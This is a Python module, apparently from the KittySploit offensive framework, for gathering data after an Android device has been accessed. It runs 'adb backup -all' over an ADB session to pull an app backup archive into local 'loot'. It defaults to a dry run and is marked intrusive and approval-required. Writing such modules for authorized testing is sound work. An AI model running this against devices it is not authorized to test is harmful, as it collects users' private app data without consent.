#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Trigger deprecated adb backup flow (lab / authorized device only)."""

import os

from kittysploit import *
from lib.post.adb.session import AdbSessionMixin


class Module(Post, AdbSessionMixin):
    __info__ = {
        "name": "ADB Backup Pull",
        "description": (
            "Runs `adb backup` to pull an encrypted backup archive to local loot. "
            "Requires user approval on device UI when backup is not disabled."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.ANDROID,
        "tags": ["android", "adb", "backup", "gather", "post"],
        "agent": {"risk": "intrusive", "approval_required": True, "produces": ["loot"]},
    }

    local_file = OptString("output/adb/backup.ab", "Local backup archive path", False)
    all_apps = OptBool(True, "Pass -all to backup", False)
    dry_run = OptBool(True, "Print command only", False)

    def run(self):
        local = os.path.abspath(str(self.local_file or "output/adb/backup.ab"))
        os.makedirs(os.path.dirname(local), exist_ok=True)
        args = f"backup -f {shlex_quote(local)}"
        if self.all_apps:
            args += " -all"
        print_status(f"Host command: adb {args}")
        if self.dry_run:
            print_warning("dry_run — not executing (set dry_run false in lab)")
            return True
        out = self.adb_host_run(args)
        if out.strip():
            print_info(out.strip()[:2000])
        if os.path.isfile(local):
            print_success(f"Backup archive: {local} ({os.path.getsize(local)} bytes)")
            return True
        print_warning("Backup file not created — user may have declined on device")
        return False


def shlex_quote(s: str) -> str:
    if not s:
        return "''"
    if " " in s or "'" in s:
        return "'" + s.replace("'", "'\\''") + "'"
    return s